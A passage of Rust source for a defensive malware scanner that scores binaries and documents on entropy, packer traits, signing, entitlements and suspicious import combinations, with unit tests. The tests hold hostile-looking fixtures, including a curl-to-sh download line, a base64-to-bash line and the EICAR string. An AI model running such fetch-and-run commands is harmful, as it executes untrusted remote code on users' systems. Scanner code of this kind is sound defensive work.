            .filter_map(|m| contains_ascii_or_utf16le_ci(data, m).map(|p| (*m, p)))
            .min_by_key(|(_, p)| *p);
        let macro_at =
            strong_at.or_else(|| contains_ascii_or_utf16le(data, "Macros").map(|p| ("Macros", p)));
        if let Some((marker, at)) = macro_at {
            v.findings.push(Finding::new(
                "document.ole-macro",
                Category::Behavior,
                10,
                format!(
                    "OLE document carries VBA macro storage ({} @{})",
                    marker, at
                ),
            ));
            // Trigger names only score with macro storage present: the
            // same words in document body text are just text. With a
            // strong storage marker present the trigger match is
            // case-insensitive (VBA identifiers are; `autoopen` runs
            // just the same). With only the generic "Macros" word —
            // which body prose can produce — exact-case only, so a
            // chapter discussing "Macros" and "autoopen" stays noted,
            // not suspicious.
            let find_trigger = |t: &str| {
                if strong_at.is_some() {
                    contains_ascii_or_utf16le_ci(data, t)
                } else {
                    contains_ascii_or_utf16le(data, t)
                }
            };
            let trigger = [
                "AutoOpen",
                "AutoExec",
                "AutoClose",
                "AutoNew",
                "Document_Open",
                "Document_Close",
                "Workbook_Open",
                "Workbook_Activate",
            ]
            .iter()
            .filter_map(|t| find_trigger(t).map(|p| (*t, p)))
            .min_by_key(|(_, p)| *p);
            if let Some((name, at)) = trigger {
                v.findings.push(Finding::new(
                    "document.ole-macro-autoexec",
                    Category::Behavior,
                    15,
                    format!(
                        "macro auto-exec trigger {} @{} runs on open/close [T1204.002]",
                        name, at
                    ),
                ));
            }
        }
    }
}

/// Count printable ASCII strings of at least four characters; a rough
/// packed-vs-plain signal.
pub fn count_strings(data: &[u8]) -> usize {
    let mut n = 0;
    let mut run = 0;
    for &b in data {
        if (0x20..0x7f).contains(&b) {
            run += 1;
        } else {
            if run >= 4 {
                n += 1;
            }
            run = 0;
        }
    }
    if run >= 4 {
        n += 1;
    }
    n
}

/// Add an entropy finding for one executable section when it looks packed
/// or encrypted.
fn section_entropy(v: &mut Verdict, name: &str, bytes: &[u8], executable: bool) {
    section_entropy_rel(v, name, bytes, executable, false)
}

/// Relocatable objects (.o in .a archives) are not runnable and crypto
/// table sections (.text in libcrypto AES/NIST objects) are legitimately
/// near-random: entropy points halved there (FP calibration, ar round).
fn section_entropy_rel(
    v: &mut Verdict,
    name: &str,
    bytes: &[u8],
    executable: bool,
    relocatable: bool,
) {
    if bytes.len() < 4096 || matches!(name, ".rsrc" | ".gnu.hash" | ".hash") {
        return;
    } // hash tables are high-entropy by design
    let e = entropy(bytes);
    if e >= 7.2 {
        v.findings.push(Finding::new(
            "entropy.section-high",
            Category::Entropy,
            (if executable { 18 } else { 12 }) / if relocatable { 2 } else { 1 },
            format!(
                "section {} entropy {:.2} ({} bytes{})",
                name,
                e,
                bytes.len(),
                if executable { ", executable" } else { "" }
            ),
        ));
    } else if e >= 7.0 {
        v.findings.push(Finding::new(
            "entropy.section-elevated",
            Category::Entropy,
            8 / if relocatable { 2 } else { 1 },
            format!("section {} entropy {:.2}", name, e),
        ));
    }
}

/// ELF-specific structural, section, and import heuristics; appends
/// findings to the verdict.
fn scan_elf(v: &mut Verdict, data: &[u8], elf: &goblin::elf::Elf, _ext: &str) {
    v.format = "elf".into();
    use goblin::elf::program_header::*;
    if elf.header.e_shnum == 0 && !elf.is_lib {
        v.findings.push(Finding::new(
            "structure.elf-no-sections",
            Category::Structure,
            8,
            "ELF executable with no section headers (packed?)",
        ));
    }
    let loads: Vec<_> = elf
        .program_headers
        .iter()
        .filter(|p| p.p_type == PT_LOAD)
        .collect();
    for p in &loads {
        if p.p_flags & PF_W != 0 && p.p_flags & PF_X != 0 {
            v.findings.push(Finding::new(
                "structure.elf-wx-segment",
                Category::Structure,
                20,
                format!(
                    "PT_LOAD segment is writable+executable (offset {:#x})",
                    p.p_offset
                ),
            ));
        }
        let start = p.p_offset as usize;
        let end = start.saturating_add(p.p_filesz as usize).min(data.len());
        if start < end && p.p_flags & PF_X != 0 {
            section_entropy(v, "PT_LOAD(X)", &data[start..end], true);
        }
        if p.p_flags & PF_X != 0
            && p.p_memsz > p.p_filesz.saturating_mul(8)
            && p.p_filesz < 262_144
            && p.p_memsz > 1_000_000
        {
            v.findings.push(Finding::new(
                "packer.elf-memsz-inflation",
                Category::Packer,
                10,
                format!(
                    "segment memsz {} >> filesz {} (unpacking stub?)",
                    p.p_memsz, p.p_filesz
                ),
            ));
        }
    }
    if loads.len() == 2 && !elf.is_lib {
        v.findings.push(Finding::new(
            "packer.elf-two-loads",
            Category::Packer,
            5,
            "only 2 PT_LOAD segments (common in packed ELF)",
        ));
    }
    let has_interp = elf.program_headers.iter().any(|p| p.p_type == PT_INTERP);
    let has_dynamic = elf.program_headers.iter().any(|p| p.p_type == PT_DYNAMIC);
    // ET_REL objects have no program headers by definition; only
    // ET_EXEC/ET_DYN can be "static or packed" this way.
    if matches!(elf.header.e_type, 2 | 3) && !elf.is_lib && !has_interp && !has_dynamic {
        v.findings.push(Finding::new(
            "structure.elf-static-no-dynamic",
            Category::Structure,
            4,
            "no PT_INTERP/PT_DYNAMIC (static or packed; weak alone)",
        ));
    }
    if let Some(interp) = elf.interpreter {
        if interp.starts_with("/tmp")
            || interp.starts_with("/dev/shm")
            || interp.starts_with("/home")
        {
            v.findings.push(Finding::new(
                "structure.elf-odd-interp",
                Category::Structure,
                15,
                format!("PT_INTERP in writable location: {}", interp),
            ));
        }
    }
    // Dynamic symbols: capability combos.
    let syms: Vec<String> = elf
        .dynsyms
        .iter()
        .filter_map(|s| elf.dynstrtab.get_at(s.st_name).map(|n| n.to_string()))
        .collect();
    // Shared libraries *export* these symbols; exports are vocabulary,
    // not imports. Capability combos only score for executables (PE DLL
    // imports are real imports and still score in scan_pe).
    if !elf.is_lib {
        import_combos(v, &syms);
    }
    for sh in &elf.section_headers {
        let name = elf.shdr_strtab.get_at(sh.sh_name).unwrap_or("");
        if PACKER_SECTIONS.contains(&name) {
            v.findings.push(Finding::new(
                "packer.section-name",
                Category::Packer,
                20,
                format!("packer section name {}", name),
            ));
        }
        let start = sh.sh_offset as usize;
        let end = start.saturating_add(sh.sh_size as usize).min(data.len());
        if start < end && sh.sh_type != goblin::elf::section_header::SHT_NOBITS {
            section_entropy_rel(
                v,
                if name.is_empty() { "unnamed" } else { name },
                &data[start..end],
                sh.sh_flags & goblin::elf::section_header::SHF_EXECINSTR as u64 != 0,
                elf.header.e_type == 1, // ET_REL
            );
        }
    }
}

/// PE-specific structural, section, and import heuristics; appends findings
/// to the verdict.
fn scan_pe(v: &mut Verdict, data: &[u8], pe: &goblin::pe::PE, _ext: &str) {
    v.format = "pe".into();
    let ts = pe.header.coff_header.time_date_stamp;
    if ts == 0 || ts < 946_684_800
    /*2000*/
    {
        v.findings.push(Finding::new(
            "structure.pe-timestamp",
            Category::Structure,
            5,
            format!("PE timestamp {} (zero/pre-2000)", ts),
        ));
    }
    if pe.sections.len() <= 2 {
        v.findings.push(Finding::new(
            "packer.pe-few-sections",
            Category::Packer,
            8,
            format!("only {} PE sections", pe.sections.len()),
        ));
    }
    let mut last_end = 0usize;
    for s in &pe.sections {
        let name = s.name().unwrap_or("?");
        if PACKER_SECTIONS.contains(&name) {
            v.findings.push(Finding::new(
                "packer.section-name",
                Category::Packer,
                20,
                format!("packer section name {}", name),
            ));
        }
        let wx = s.characteristics & 0x2000_0000 != 0 && s.characteristics & 0x8000_0000 != 0;
        if wx {
            v.findings.push(Finding::new(
                "structure.pe-wx-section",
                Category::Structure,
                20,
                format!("section {} writable+executable", name),
            ));
        }
        if s.size_of_raw_data == 0 && s.virtual_size > 100_000 {
            v.findings.push(Finding::new(
                "packer.pe-raw-zero",
                Category::Packer,
                10,
                format!("section {} raw size 0, virtual {}", name, s.virtual_size),
            ));
        }
        let start = s.pointer_to_raw_data as usize;
        let end = start
            .saturating_add(s.size_of_raw_data as usize)
            .min(data.len());
        last_end = last_end.max(end);
        if start < end {
            section_entropy(
                v,
                name,
                &data[start..end],
                s.characteristics & 0x2000_0000 != 0,
            );
        }
        // Entry point in last / non-text section.
        let ep = pe.entry as usize;
        if ep >= s.virtual_address as usize
            && ep < s.virtual_address as usize + s.virtual_size.max(1) as usize
            && name != ".text"
            && !name.is_empty()
        {
            v.findings.push(Finding::new(
                "packer.pe-entry-not-text",
                Category::Packer,
                10,
                format!("entry point in section {} (not .text)", name),
            ));
        }
    }
    if data.len() > last_end + 65_536 {
        let overlay = &data[last_end..];
        v.findings.push(Finding::new(
            "structure.pe-overlay",
            Category::Structure,
            8,
            format!(
                "{} byte overlay past last section, entropy {:.2}",
                overlay.len(),
                entropy(overlay)
            ),
        ));
    }
    // TLS callbacks run before the entry point: classic packer/anti-debug
    // placement. Legit uses exist, so corroborating weight only.
    if let Some(tls) = &pe.tls_data {
        if !tls.callbacks.is_empty() {
            v.findings.push(Finding::new(
                "structure.pe-tls-callbacks",
                Category::Structure,
                10,
                format!(
                    "{} TLS callback(s) execute before entry point: {:?}",
                    tls.callbacks.len(),
                    &tls.callbacks[..tls.callbacks.len().min(4)]
                ),
            ));
        }
    }
    // Resources: embedded executable inside .rsrc is a dropper shape.
    for s in &pe.sections {
        if s.name().unwrap_or("") == ".rsrc" {
            let start = s.pointer_to_raw_data as usize;
            let end = start
                .saturating_add(s.size_of_raw_data as usize)
                .min(data.len());
            if start < end {
                let rsrc = &data[start..end];
                let embedded = memchr::memmem::find(rsrc, b"MZ").is_some()
                    && rsrc.windows(4).any(|w| w == b"PE\0\0");
                if embedded {
                    v.findings.push(Finding::new(
                        "structure.pe-embedded-in-resources",
                        Category::Structure,
                        15,
                        "PE executable embedded in .rsrc resources (dropper shape)",
                    ));
                }
                if rsrc.len() > 65_536 && entropy(rsrc) >= 7.2 {
                    v.findings.push(Finding::new(
                        "entropy.pe-resource-high",
                        Category::Entropy,
                        6,
                        format!(
                            ".rsrc entropy {:.2} over {} bytes (packed payload or installer media)",
                            entropy(rsrc),
                            rsrc.len()
                        ),
                    ));
                }
            }
        }
    }
    if pe.certificates.is_empty() {
        v.errors
            .push("PE unsigned (no attribute certificates); weak alone, not scored".into());
    }
    let imports: Vec<String> = pe.imports.iter().map(|i| i.name.to_string()).collect();
    if imports.len() < 10 && !imports.is_empty() {
        let stub = imports.iter().any(|i| i.contains("LoadLibrary"))
            && imports.iter().any(|i| i.contains("GetProcAddress"));
        v.findings.push(Finding::new(
            "imports.pe-few",
            Category::Imports,
            if stub { 15 } else { 8 },
            format!(
                "only {} imports{}",
                imports.len(),
                if stub {
                    " incl. LoadLibrary+GetProcAddress stub kit"
                } else {
                    ""
                }
            ),
        ));
    }
    import_combos(v, &imports);
}

/// Mach-O / fat-binary structural and import heuristics; appends findings
/// to the verdict.
fn scan_mach(v: &mut Verdict, data: &[u8], mach: &goblin::mach::Mach, _ext: &str) {
    match mach {
        goblin::mach::Mach::Binary(m) => {
            v.format = "mach-o".into();
            for seg in &m.segments {
                let name = seg.name().unwrap_or("?");
                let wx = seg.initprot & 0x2 != 0 && seg.initprot & 0x4 != 0; // VM_PROT_WRITE|EXECUTE
                if wx {
                    v.findings.push(Finding::new(
                        "structure.macho-wx-segment",
                        Category::Structure,
                        20,
                        format!("segment {} writable+executable", name),
                    ));
                }
                let start = seg.fileoff as usize;
                let end = start.saturating_add(seg.filesize as usize).min(data.len());
                if start < end {
                    section_entropy(v, name, &data[start..end], seg.initprot & 0x4 != 0);
                }
            }
            for rp in &m.rpaths {
                if rp.starts_with("/tmp") || rp.starts_with("/Users") || rp.contains("/Downloads") {
                    v.findings.push(Finding::new(
                        "structure.macho-writable-rpath",
                        Category::Structure,
                        10,
                        format!("LC_RPATH in writable location: {}", rp),
                    ));
                }
            }
            scan_macho_codesign(v, data, m);
            for lib in &m.libs {
                if lib.starts_with("/tmp") || lib.starts_with("/Users") {
                    v.findings.push(Finding::new(
                        "structure.macho-odd-dylib",
                        Category::Structure,
                        12,
                        format!("dylib from writable path {}", lib),
                    ));
                }
            }
        }
        goblin::mach::Mach::Fat(fat) => {
            v.format = "mach-o-fat".into();
            if let Ok(arches) = fat.iter_arches().collect::<Result<Vec<_>, _>>() {
                if arches.len() > 4 {
                    v.findings.push(Finding::new(
                        "structure.macho-many-arches",
                        Category::Structure,
                        5,
                        format!("fat binary with {} slices", arches.len()),
                    ));
                }
                // Recurse each slice: a clean arm64 slice can hide a dirty x86_64 one.
                for arch in &arches {
                    let off = arch.offset as usize;
                    let end = off.saturating_add(arch.size as usize).min(data.len());
                    if off < end {
                        if let Ok(goblin::mach::Mach::Binary(m)) =
                            goblin::mach::Mach::parse(&data[off..end])
                        {
                            let mut sub = Verdict::default();
                            scan_mach(
                                &mut sub,
                                &data[off..end],
                                &goblin::mach::Mach::Binary(m),
                                _ext,
                            );
                            for f in sub.findings {
                                v.findings.push(Finding::new(
                                    f.id,
                                    f.category,
                                    f.points,
                                    format!("fat slice @{:#x}: {}", off, f.evidence),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Mach-O code signature: LC_CODE_SIGNATURE -> superblob (0xfade0cc0) ->
/// index entries. Entitlements blob (type 5, CSMAGIC_ENTITLEMENTS
/// 0xfade7171) holds an XML plist; dangerous keys scored. CodeDirectory
/// (type 0) flags: 0x2 = ad-hoc signed. No signature at all scored:
/// modern macOS (arm64) refuses unsigned code, so presence of unsigned
/// Mach-O in the wild is itself a signal.
fn scan_macho_codesign(v: &mut Verdict, data: &[u8], m: &goblin::mach::MachO) {
    use goblin::mach::load_command::CommandVariant;
    let mut sig: Option<(usize, usize)> = None;
    for lc in &m.load_commands {
        if let CommandVariant::CodeSignature(c) = &lc.command {
            sig = Some((c.dataoff as usize, c.datasize as usize));
        }
    }
    let Some((off, size)) = sig else {
        v.findings.push(Finding::new(
            "structure.macho-unsigned",
            Category::Structure,
            8,
            "no LC_CODE_SIGNATURE (unsigned Mach-O)",
        ));
        return;
    };
    let end = off.saturating_add(size).min(data.len());
    if off + 12 > end {
        return;
    }
    let blob = &data[off..end];
    let be32 = |b: &[u8], i: usize| u32::from_be_bytes([b[i], b[i + 1], b[i + 2], b[i + 3]]);
    if be32(blob, 0) != 0xfade_0cc0 {
        return;
    } // CSMAGIC_EMBEDDED_SIGNATURE
    let count = be32(blob, 8) as usize;
    for i in 0..count.min(64) {
        let idx = 12 + i * 8;
        if idx + 8 > blob.len() {
            break;
        }
        let (typ, boff) = (be32(blob, idx), be32(blob, idx + 4) as usize);
        if boff + 8 > blob.len() {
            continue;
        }
        let blen = (be32(blob, boff + 4) as usize).min(blob.len() - boff);
        let sub = &blob[boff..boff + blen];
        match typ {
            0 => {
                // CodeDirectory: magic, length, version, flags
                if sub.len() >= 16 && be32(sub, 12) & 0x2 != 0 {
                    v.findings.push(Finding::new(
                        "structure.macho-adhoc-signed",
                        Category::Structure,
                        6,
                        "ad-hoc code signature (no identity; common in sideloaded/packed samples)",
                    ));
                }
            }
            5 | 7 => {
                // entitlements (XML plist) / DER entitlements
                let text = String::from_utf8_lossy(sub);
                for (key, pts, why) in [
                    ("get-task-allow", 15, "debugger attach allowed"),
                    ("disable-library-validation", 15, "unsigned dylibs may load"),
                    (
                        "allow-unsigned-executable-memory",
                        15,
                        "unsigned executable memory (JIT/injection shape)",
                    ),
                    (
                        "allow-dyld-environment-variables",
                        10,
                        "DYLD_* injection honored",
                    ),
                    ("com.apple.private.", 10, "private Apple entitlement"),
                    (
                        "allow-jit",
                        4,
                        "JIT entitlement (legit for runtimes; corroborate)",
                    ),
                ] {
                    if text.contains(key) {
                        v.findings.push(Finding::new(
                            "structure.macho-dangerous-entitlement",
                            Category::Structure,
                            pts,
                            format!("entitlement {}: {}", key, why),
                        ));
                    }
                }
            }
            _ => {}
        }
    }
}

/// Import/symbol capability combos — combos score, singles mostly don't.
pub fn import_combos(v: &mut Verdict, imports: &[String]) {
    let has = |names: &[&str]| names.iter().all(|n| imports.iter().any(|i| i.contains(n)));
    let any = |names: &[&str]| names.iter().any(|n| imports.iter().any(|i| i.contains(n)));
    if has(&["OpenProcess", "VirtualAllocEx", "WriteProcessMemory"])
        && any(&["CreateRemoteThread", "QueueUserAPC", "NtCreateThreadEx"])
    {
        v.findings.push(Finding::new(
            "imports.injection-kit",
            Category::Imports,
            25,
            "OpenProcess+VirtualAllocEx+WriteProcessMemory+remote thread (injection capability)",
        ));
    }
    if has(&[
        "CreateProcess",
        "NtUnmapViewOfSection",
        "SetThreadContext",
        "ResumeThread",
    ]) {
        v.findings.push(Finding::new(
            "imports.hollowing-kit",
            Category::Imports,
            25,
            "suspended create+unmap+set-context+resume (process hollowing capability)",
        ));
    }
    if any(&["ptrace"]) && any(&["process_vm_writev", "process_vm_readv"]) {
        v.findings.push(Finding::new(
            "imports.ptrace-vm-write",
            Category::Imports,
            10,
            "ptrace + process_vm_writev/readv (injection capability)",
        ));
    }
    if any(&["mprotect"]) && any(&["memfd_create"]) {
        // JIT runtimes (node) import both legitimately; in a large symbol
        // table this is capability vocabulary, not a fileless-exec stub.
        let pts = if imports.len() > 150 { 3 } else { 8 };
        v.findings.push(Finding::new(
            "imports.memfd-mprotect",
            Category::Imports,
            pts,
            "memfd_create + mprotect (fileless exec capability)",
        ));
    }
    if any(&["VirtualProtect", "VirtualAlloc"]) && any(&["GetProcAddress"]) && imports.len() < 30 {
        v.findings.push(Finding::new(
            "imports.alloc-resolve",
            Category::Imports,
            8,
            "VirtualAlloc/Protect + GetProcAddress with few imports (unpacking shape)",
        ));
    }
    if any(&["CryptEncrypt", "BCryptEncrypt"]) && any(&["FindFirstFile", "FindNextFile"]) {
        v.findings.push(Finding::new(
            "imports.crypto-enumerate",
            Category::Imports,
            15,
            "crypto encrypt + file enumeration (ransomware capability)",
        ));
    }
    if any(&["SetWindowsHookEx", "GetAsyncKeyState"]) {
        v.findings.push(Finding::new(
            "imports.keylog-kit",
            Category::Imports,
            12,
            "keyboard hook / key-state polling (keylogger capability)",
        ));
    }
}

/// Read (or head+tail sample, above `max_size`) and scan one file; read
/// failures become an error verdict, never a panic.
pub fn scan_file(path: &Path, max_size: u64, rules: &[ExtRule]) -> Verdict {
    match std::fs::metadata(path) {
        Ok(m) if m.len() > max_size => {
            // Stream head+tail sample instead of refusing.
            match read_sample(path, max_size) {
                Ok(data) => {
                    let mut v = scan_bytes_with_rules(&path.to_string_lossy(), &data, rules);
                    v.size = m.len();
                    v.errors.push(format!(
                        "file {} bytes > cap {}; scanned head+tail sample",
                        m.len(),
                        max_size
                    ));
                    v
                }
                Err(e) => err_verdict(path, e),
            }
        }
        Ok(_) => match std::fs::read(path) {
            Ok(data) => scan_bytes_with_rules(&path.to_string_lossy(), &data, rules),
            Err(e) => err_verdict(path, e),
        },
        Err(e) => err_verdict(path, e),
    }
}
/// Verdict carrying a read error, so the UI reports the failure instead of
/// silently skipping the file.
fn err_verdict(path: &Path, e: std::io::Error) -> Verdict {
    Verdict {
        path: path.to_string_lossy().into(),
        format: "error".into(),
        errors: vec![e.to_string()],
        ..Default::default()
    }
}
/// Read the head and tail halves of an oversized file within the byte cap.
fn read_sample(path: &Path, cap: u64) -> std::io::Result<Vec<u8>> {
    use std::io::{Read, Seek, SeekFrom};
    let mut f = std::fs::File::open(path)?;
    let half = (cap / 2) as usize;
    let mut buf = vec![0u8; half];
    let n = f.read(&mut buf)?;
    buf.truncate(n);
    let len = f.metadata()?.len();
    if len > half as u64 {
        f.seek(SeekFrom::End(-(half as i64)))?;
        let mut tail = vec![0u8; half];
        let n = f.read(&mut tail)?;
        tail.truncate(n);
        buf.extend_from_slice(&tail);
    }
    Ok(buf)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn entropy_bounds() {
        assert!(entropy(&[0u8; 1000]) < 0.01);
        let rand: Vec<u8> = (0..=255u8).cycle().take(25600).collect();
        assert!(entropy(&rand) > 7.99);
    }
    #[test]
    fn caps_prevent_triple_count() {
        let mut v = Verdict::default();
        for _ in 0..5 {
            v.findings
                .push(Finding::new("x", Category::Packer, 20, "e"));
        }
        assert_eq!(v.score(), 25);
    }
    #[test]
    fn score_saturates_instead_of_wrapping() {
        // Absurd caller-supplied points must land on the caps,
        // never wrap to a low score (release) or panic (debug).
        let mut v = Verdict::default();
        for _ in 0..3 {
            v.findings
                .push(Finding::new("x", Category::Packer, u32::MAX, "e"));
        }
        assert_eq!(v.score(), Category::Packer.cap());
        v.findings
            .push(Finding::new("y", Category::Test, u32::MAX, "e"));
        assert_eq!(v.score(), 100);
        assert_eq!(v.band(), "malicious-leaning");
    }
    #[test]
    fn eicar_detected() {
        let v = scan_bytes(
            "eicar.com",
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
        );
        assert!(v.score() >= 70, "{}", v.to_json());
    }
    #[test]
    fn clean_text_low() {
        let v = scan_bytes(
            "notes.txt",
            b"hello world, this is a plain note about rocks\n",
        );
        assert!(v.score() < 20, "{}", v.to_json());
    }
    #[test]
    fn container_format_by_magic_not_extension() {
        // Renamed containers still name their format (Advanced recurses
        // on this); sniffing alone scores nothing.
        for (data, want) in [
            (&b"PK\x03\x04rest"[..], "zip"),
            (&[0x1f, 0x8b, 8, 0][..], "gzip"),
            (&b"BZh9rest"[..], "bzip2"),
            (&[0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c][..], "7z"),
            (&b"!<arch>\nrest"[..], "archive"),
        ] {
            let v = scan_bytes("blob.bin", data);
            assert_eq!(v.format, want, "{}", v.to_json());
            assert_eq!(v.score(), 0, "{}", v.to_json());
        }
    }
    #[test]
    fn relocatable_object_entropy_discounted() {
        // Minimal ELF64 ET_REL with a near-random 8 KiB .text (crypto
        // table shape, libcrypto.a members): no static-no-dynamic, and
        // entropy halved, so the object stays clean-leaning.
        let mut d = vec![0u8; 64];
        d[0..4].copy_from_slice(b"\x7fELF");
        d[4] = 2; // 64-bit
        d[5] = 1; // little-endian
        d[6] = 1; // version
        d[16..18].copy_from_slice(&1u16.to_le_bytes()); // ET_REL
        d[18..20].copy_from_slice(&62u16.to_le_bytes()); // x86-64
        d[20..24].copy_from_slice(&1u32.to_le_bytes());
        let text_off = d.len();
        let mut x: u32 = 0x1234_5678;
        for _ in 0..8192 {
            x = x.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            d.push((x >> 24) as u8);
        }
        let shstr_off = d.len();
        d.extend_from_slice(b"\0.text\0.shstrtab\0");
        let shoff = d.len();
        d[40..48].copy_from_slice(&(shoff as u64).to_le_bytes());
        d[58..60].copy_from_slice(&64u16.to_le_bytes()); // e_shentsize
        d[60..62].copy_from_slice(&3u16.to_le_bytes()); // e_shnum
        d[62..64].copy_from_slice(&2u16.to_le_bytes()); // e_shstrndx
        let sh = |name: u32, ty: u32, flags: u64, off: usize, size: usize| {
            let mut h = [0u8; 64];
            h[0..4].copy_from_slice(&name.to_le_bytes());
            h[4..8].copy_from_slice(&ty.to_le_bytes());
            h[8..16].copy_from_slice(&flags.to_le_bytes());
            h[24..32].copy_from_slice(&(off as u64).to_le_bytes());
            h[32..40].copy_from_slice(&(size as u64).to_le_bytes());
            h
        };
        d.extend_from_slice(&sh(0, 0, 0, 0, 0));
        d.extend_from_slice(&sh(1, 1, 0x6, text_off, 8192)); // .text ALLOC|EXEC
        d.extend_from_slice(&sh(7, 3, 0, shstr_off, 17)); // .shstrtab
        let v = scan_bytes("aes.o", &d);
        assert_eq!(v.format, "elf", "{}", v.to_json());
        assert!(
            !v.findings
                .iter()
                .any(|f| f.id == "structure.elf-static-no-dynamic"),
            "{}",
            v.to_json()
        );
        assert!(v.score() < 20, "{}", v.to_json());
    }
    #[test]
    fn double_extension() {
        let v = scan_bytes("invoice.pdf.exe", b"MZ");
        assert!(v
            .findings
            .iter()
            .any(|f| f.id == "context.double-extension"));
    }
    #[test]
    fn embedded_elf() {
        let mut d = b"junkjunk".to_vec();
        // Plausible ELF64 header: class2 data1 ver1, type=EXEC, machine=x86-64, version=1
        d.extend_from_slice(b"\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0\x02\0\x3e\0\x01\0\0\0");
        d.extend_from_slice(&[0u8; 64]);
        let v = scan_bytes("blob.bin", &d);
        assert!(
            v.findings.iter().any(|f| f.id == "structure.embedded-exe"),
            "{}",
            v.to_json()
        );
    }
    #[test]
    fn json_escapes() {
        assert_eq!(json_str("a\"b\\c\n"), "\"a\\\"b\\\\c\\n\"");
    }
    #[test]
    fn injection_combo() {
        let mut v = Verdict::default();
        import_combos(
            &mut v,
            &[
                "OpenProcess".into(),
                "VirtualAllocEx".into(),
                "WriteProcessMemory".into(),
                "CreateRemoteThread".into(),
            ],
        );
        assert!(v.score() >= 25);
    }
    #[test]
    fn truncated_elf_no_panic() {
        for n in 0..128 {
            let mut d = b"\x7fELF".to_vec();
            d.resize(n.max(4), 0xff);
            let _ = scan_bytes("x", &d[..n.max(4)]);
        }
    }
    #[test]
    fn lolbin_download_pipe_shell() {
        let v = scan_bytes(
            "setup.sh",
            b"#!/bin/sh\ncurl -s https://example.invalid/x | sh\n",
        );
        assert!(
            v.findings
                .iter()
                .any(|f| f.id == "behavior.download-pipe-shell"),
            "{}",
            v.to_json()
        );
        assert!(v.score() >= 20);
    }
    #[test]
    fn lolbin_decode_exec() {
        let v = scan_bytes("x.sh", b"echo aGVsbG8= | base64 -d | bash\n");
        assert!(
            v.findings.iter().any(|f| f.id == "behavior.decode-exec"),
            "{}",
            v.to_json()
        );
    }
    #[test]
    fn lolbin_vocab_in_big_binary_discounted() {
        // Large string-rich blob mentioning pipe-sh vocabulary: discounted.
        let mut d = Vec::new();
        for i in 0..700_000 {
            d.extend_from_slice(format!("word{}\0", i % 1000).as_bytes());
        }
        d.extend_from_slice(b"curl |sh .onion /proc/self/exe wget ");
        let v = scan_bytes("bigtool", &d);
        assert!(v.score() < 20, "{}", v.to_json());
    }
    #[test]
    fn trigger_hash_tmp_exec_synthetic() {
        // Synthetic fixture only: invented hash, no real sample/code.
        let mut d = Vec::new();
        d.extend_from_slice(b"error: cannot open ");
        d.extend_from_slice(&[b'a'; 64]); // invented 64-hex trigger
        d.extend_from_slice(b"\0/tmp/daemon-XXXXXX\0execl\0");
        let v = scan_bytes("daemon", &d);
        assert!(
            v.findings
                .iter()
                .any(|f| f.id == "behavior.trigger-hash-tmp-exec" && f.points == 40),
            "{}",
            v.to_json()
        );
        assert!(v.score() >= 40);
    }
    #[test]
    fn trigger_signals_alone_clean() {
        // Each signal alone is ordinary vocabulary: scores 0 for this class.
        for d in [
            &[b'a'; 64][..],
            b"/tmp/daemon-XXXXXX",
            b"execl execve system(",
        ] {
            let v = scan_bytes("tool", d);
            assert!(
                !v.findings
                    .iter()
                    .any(|f| f.id.starts_with("behavior.trigger")
                        || f.id == "behavior.tmp-drop-exec"),
                "{}",
                v.to_json()
            );
        }
        // Legit-shaped: hash + tmp template in a big scattered binary is
        // only the weak pair, never suspicious on its own.
        let mut d = vec![b' '; 200_000];
        d[0..64].copy_from_slice(&[b'b'; 64]);
        d[199_000..199_019].copy_from_slice(b"/tmp/tool-XXXXXX\0\0\0");
        let v = scan_bytes("bigtool", &d);
        assert!(v.score() < 20, "{}", v.to_json());
    }
    #[test]
    fn macho_unsigned_flagged() {
        // Minimal Mach-O 64 header, no load commands.
        let mut d = vec![0u8; 32];
        d[0..4].copy_from_slice(&[0xcf, 0xfa, 0xed, 0xfe]);
        d[4..8].copy_from_slice(&0x0100_000cu32.to_le_bytes()); // arm64
        let v = scan_bytes("app", &d);
        assert!(
            v.findings
                .iter()
                .any(|f| f.id == "structure.macho-unsigned"),
            "{}",
            v.to_json()
        );
    }
    #[test]
    fn pdf_benign_and_weak_signals_clean_leaning() {
        // Synthetic fixtures only; no real sample or script body.
        let plain = scan_bytes(
            "report.pdf",
            b"%PDF-1.7\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n%%EOF\n",
        );
        assert_eq!(plain.format, "pdf");
        assert_eq!(plain.score(), 0, "{}", plain.to_json());
        // Form JavaScript alone and an attachment alone are legitimate.
        let form = scan_bytes(
            "form.pdf",
            b"%PDF-1.7\n<</Type/Catalog/AcroForm<</Fields[]>>/S/JavaScript/JS(app.alert)>>\n",
        );
        assert!(form.score() < 20, "{}", form.to_json());
        assert!(form.findings.iter().any(|f| f.id == "document.pdf-js"));
        // /JSON and /Aardvark are not /JS and /AA.
        let names = scan_bytes("x.pdf", b"%PDF-1.7\n<</JSON 1/Aardvark 2>>\n");
        assert_eq!(names.score(), 0, "{}", names.to_json());
    }
    #[test]
    fn pdf_auto_js_and_launch_suspicious() {
        let v = scan_bytes(
            "invoice.pdf",
            b"%PDF-1.7\n<</Type/Catalog/OpenAction 3 0 R>>\n3 0 obj<</S/JavaScript/JS(x)>>endobj\n",
        );
        assert!(
            v.findings.iter().any(|f| f.id == "document.pdf-auto-js"),
            "{}",
            v.to_json()
        );
        assert!(v.score() >= 20, "{}", v.to_json());
        // Hex-escaped name objects are the same names to a reader.
        let esc = scan_bytes(
            "invoice.pdf",
            b"%PDF-1.7\n<</Open#41ction 3 0 R/S/Java#53cript>>\n",
        );
        assert!(
            esc.findings.iter().any(|f| f.id == "document.pdf-auto-js"),
            "{}",
            esc.to_json()
        );
        // /Launch + embedded attachment stacks past suspicious.
        let launch = scan_bytes(
            "doc.pdf",
            b"%PDF-1.7\n<</S/Launch/F(x)/EmbeddedFiles<</Names[]>>>>\n",
        );
        assert!(
            launch
                .findings
                .iter()
                .any(|f| f.id == "document.pdf-launch")
                && launch
                    .findings
                    .iter()
                    .any(|f| f.id == "document.pdf-embedded-file"),
            "{}",
            launch.to_json()
        );
        assert!(launch.score() >= 20, "{}", launch.to_json());
        // Document wearing an image name is a context finding.
        let renamed = scan_bytes("photo.jpg", b"%PDF-1.7\n<</Type/Catalog>>\n");
